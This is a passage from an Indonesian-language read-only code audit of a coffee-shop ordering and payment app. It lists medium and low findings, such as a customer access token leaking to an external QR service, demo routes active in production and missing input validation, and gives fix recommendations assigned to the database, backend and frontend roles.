- **Deskripsi Masalah:** Jika admin belum mengatur gambar QRIS asli, backend menyajikan URL placeholder `placehold.co` dan frontend menyajikan SVG 25×25 dummy dengan teks hardcoded `Sangray Kopi & Culture` dan `NMID: ID1026000123456` yang tetap bisa diunduh.
- **Dampak:** Pelanggan mencoba memindai QR palsu/placeholder dan gagal membayar, menurunkan kepercayaan terhadap aplikasi.
- **Rekomendasi Perbaikan:** Hapus matriks QR dummy & URL `placehold.co`; tampilkan pesan konfigurasi belum tersedia (dan nonaktifkan opsi QRIS di checkout jika `qrisImageUrl` belum diunggah admin).

#### [M-03] Residu Fallback `localStorage` Lintas-Peran (`sangray_v2_payment_proofs`) & Rute Demo Publik Aktif di Produksi
- **Lokasi:**
  - `frontend/src/views/PaymentV2View.vue:63-65, 226-281, 306-314`
  - `frontend/src/utils/adminOrderHelpers.ts:307-314`
  - `frontend/src/utils/v2OrderHelper.ts:193-205`
- **Deskripsi Masalah:**
  1. Rute `/pembayaran/demo-qris` dan `/pembayaran/demo-transfer` aktif tanpa guard `import.meta.env.DEV` dan menuliskan order palsu ke `sangray_v2_user_orders`.
  2. `getOrderPaymentProofUrl()` dan `hasSubmittedPaymentProof()` masih melakukan fallback membaca `localStorage` (`sangray_v2_payment_proofs`), yang dapat memicu perbedaan tampilan status antara browser pelanggan vs server/admin.
- **Dampak:** Data demo mencemari riwayat pesanan pelanggan nyata dan state bukti bayar bisa tampak "sudah terkirim" di UI padahal belum tersimpan di server.
- **Rekomendasi Perbaikan:** Batasi rute demo hanya untuk `import.meta.env.DEV` (atau hapus), dan jadikan field dari API server (`paymentProofUrl`, `paymentSubmittedAt`) sebagai satu-satunya sumber kebenaran.

#### [M-04] Halaman Detail Pesanan Admin (`AdminOrderDetailV2View`) Lumpuh untuk Verifikasi Bayar & Mutasi Status (`[Irisan Audit-1 C-02]`)
- **Lokasi:** `frontend/src/views/AdminOrderDetailV2View.vue:173-176, 186, 229, 294, 343`
- **Deskripsi Masalah:** Seluruh aksi pembayaran & state machine di halaman detail admin (`confirmPayment`, `updateStatus`, `handleConfirmCancel`, `fetchOrderDetail`) melakukan guard `if (!authStore.token) return;` padahal `authStore.token` selalu `''` pasca migrasi ke HttpOnly cookie.
- **Dampak:** Kasir/admin tidak dapat memverifikasi bukti transfer, memulai persiapan, menyerahkan ke GoSend/Pickup, atau membatalkan pesanan dari halaman detail `/admin/orders/:id`.
- **Rekomendasi Perbaikan:** Hapus seluruh cek `authStore.token` dan header `Authorization: Bearer` manual di `AdminOrderDetailV2View.vue`; gunakan `authStore.isAuthenticated` dan cookie `credentials: 'include'` (serta perbaiki `err?.statusCode === 401`).

#### [M-05] `InvoiceV2View.vue` Membocorkan `accessToken` Rahasia Pelanggan ke Layanan Pihak Ketiga (`api.qrserver.com`)
- **Lokasi:** `frontend/src/views/InvoiceV2View.vue:153-160`
- **Deskripsi Masalah:** Untuk merender QR Code tautan pelacakan struk, `InvoiceV2View` mengirim URL lengkap termasuk `orderNumber` dan `accessToken` plaintext ke API eksternal `https://api.qrserver.com/v1/create-qr-code/?data=...`.
- **Dampak:** Token akses rahasia pelanggan keluar ke pihak ketiga dan terekam di server/proxy log eksternal (melanggar prinsip keamanan data & privasi transaksi).
- **Rekomendasi Perbaikan:** Generate QR Code secara lokal di browser menggunakan pustaka client-side (mis. `qrcode` canvas/SVG) tanpa mengirim `accessToken` ke layanan eksternal.

#### [M-06] DTO Order/Payment Tanpa `.strict()` & Parameter `:id`/`:orderId` Tanpa `ParseUUIDPipe` (Picu HTTP 500)
- **Lokasi:**
  - `src/modules/orders/orders.dto.ts:98-175`, `src/modules/payments/payments.dto.ts:3-24`
  - `src/modules/orders/orders.module.ts:149-167`, `src/modules/payments/payments.module.ts:297-305`
- **Deskripsi Masalah:** Schema Zod untuk mutasi status, bukti bayar, dan konfirmasi pembayaran tidak menggunakan `.strict()` (melanggar `docs/conventions.md:29`). Selain itu, parameter route `:id` / `:orderId` langsung diteruskan ke query Drizzle UUID tanpa `ParseUUIDPipe`, sehingga input non-UUID memicu error PostgreSQL `22P02` (`500 Internal Server Error`).
- **Rekomendasi Perbaikan:** Tambahkan `.strict()` pada seluruh schema DTO dan pasang `new ParseUUIDPipe()` pada parameter `:id` dan `:orderId`.

---

### D. LOW

#### [L-01] Tabel `payment_webhook_events` dan `couriers` Ada di Skema DB Namun Yatim (Dead Schema)
- **Lokasi:** `src/database/schema.ts:183-186, 269-274`
- **Detail:** Kedua tabel telah didefinisikan di skema dan migrasi, tetapi belum ada satu pun modul backend yang membaca atau menulis ke keduanya (kurir saat ini memakai `admin_users` dengan `role = 'courier'`, dan belum ada integrasi payment gateway webhook).
- **Rekomendasi:** Dokumentasikan status rencana penggunaannya di `docs/decisions.md` / `docs/project-map.md`, atau hubungkan `deliveries.courier_id` ke `admin_users.id` bila tabel `couriers` tidak lagi dipakai.

#### [L-02] Nomor WhatsApp Kasir/Dapur Hardcode & Dead Demo Code Ratusan Baris di View Pelanggan/Kurir
- **Lokasi:**
  - `frontend/src/views/TrackingV2View.vue:96, 325, 356` & `frontend/src/views/OrdersV2View.vue:587` (`6281234567890`)
  - `frontend/src/views/OrdersV2View.vue:124-292` & `frontend/src/views/CourierV2View.vue:158-375`
- **Detail:** Nomor WA di `TrackingV2View` dan `OrdersV2View` masih di-hardcode `6281234567890` alih-alih membaca `businessProfile.cashierWhatsapp` seperti `PaymentV2View.vue:182`. Data demo ratusan baris di `OrdersV2View` dan `CourierV2View` sudah dimatikan via konstanta `false` namun tetap berada di file produksi.
- **Rekomendasi:** Baca nomor WA dari `loadBusinessProfile()` dan bersihkan dead demo constants.

#### [L-03] Inkonsistensi Path Navigasi `/v2/...` vs `/...` Menyebabkan Extra Redirect Hop
- **Lokasi:** `frontend/src/views/PaymentV2View.vue:175` (`/tracking/...`), `TrackingV2View.vue:363` (`/v2/pembayaran/...`), `OrdersV2View.vue:547, 553, 560` (`/v2/...`), `AdminOrderDetailV2View.vue:174, 189, 518` (`/v2/admin...`)
- **Detail:** Route kanonis di `router/index.ts` sudah tanpa prefix `/v2`, sehingga navigasi dengan `/v2/...` selalu melewati catch-all redirect (`/v2/:pathMatch(.*)*`).
- **Rekomendasi:** Seragamkan seluruh `router.push`/`router.replace` ke path kanonis tanpa `/v2`.

#### [L-04] Status `refunded` & `partially_refunded` Tidak Dikenali Mapper UI Pembayaran
- **Lokasi:** `src/database/schema.ts:134, 166` vs `frontend/src/views/TrackingV2View.vue:508`, `frontend/src/utils/adminOrderHelpers.ts:276`, `frontend/src/components/v2/admin/orders/AdminOrderReceiptSheet.vue:123`
- **Detail:** Mapper UI hanya mengecek biner `paymentStatus === 'paid' ? 'LUNAS' : 'BELUM BAYAR'`. Jika status `refunded` atau `partially_refunded` digunakan di masa depan, UI akan keliru menampilkannya sebagai `'BELUM BAYAR'`.
- **Rekomendasi:** Buat helper terpusat `getPaymentStatusLabel(paymentStatus)` yang memetakan seluruh 5 nilai enum DB (`unpaid`, `pending`, `paid`, `partially_refunded`, `refunded`).

---

## 4. Ringkasan Rekomendasi Handoff Per Peran

1. **`role-database`:**
   - Tambahkan kolom `payment_expires_at` pada `orders` (migrasi maju) serta partial unique index `payments_order_paid_uq` pada `payments(order_id) WHERE status = 'paid'` untuk mencegah duplikasi pelunasan.
2. **`role-backend`:**
   - Terapkan State Machine Guard penuh + row-level lock (`FOR UPDATE` / conditional `WHERE`) di `updateOrderStatus` dan `confirmPayment` (**C-01, C-02, H-01**).
   - Wajibkan `accessToken` pada `submitPaymentProof`, batasi hanya status `awaiting_payment` non-COD, validasi magic bytes / migrasi ke upload file aman, dan selaraskan limit payload Express (**C-03, C-04, H-06**).
   - Implementasikan expiry server-side (`payment_expired`), catat `actorType` sesuai role + `deliveries` timestamps + entri `payments` untuk pelunasan COD, konsolidasikan skema `payment_settings`, serta tambahkan `.strict()` + `ParseUUIDPipe` (**H-02, H-03, H-04, H-05, M-01, M-06**).
3. **`role-frontend`:**
   - Gunakan `compressImageToWebpDataUrl` & filter `image/png,image/jpeg,image/webp` di `PaymentBankTransferCard.vue` (**C-03, C-04**).
   - Perbaiki `isPaymentConfirmed` untuk order COD di `PaymentV2View.vue`, hapus `authStore.token` di `AdminOrderDetailV2View.vue` + kirim `cancellationReason`, hentikan pengiriman `accessToken` ke `api.qrserver.com` di `InvoiceV2View.vue`, hapus QRIS dummy/rute demo publik, dan sinkronkan `paymentStatus` dari respons server (**H-04, H-06, M-01, M-02, M-03, M-04, M-05, L-02..L-04**).

---

## 5. Verifikasi Zero Code Change

Audit dijalankan dalam **MODE AUDIT SAJA (READ-ONLY)**. Tidak ada satu pun berkas kode aplikasi (`src/`, `frontend/`, `drizzle/`) yang dimodifikasi; satu-satunya berkas baru adalah laporan audit ini (diverifikasi melalui `git status --short`).
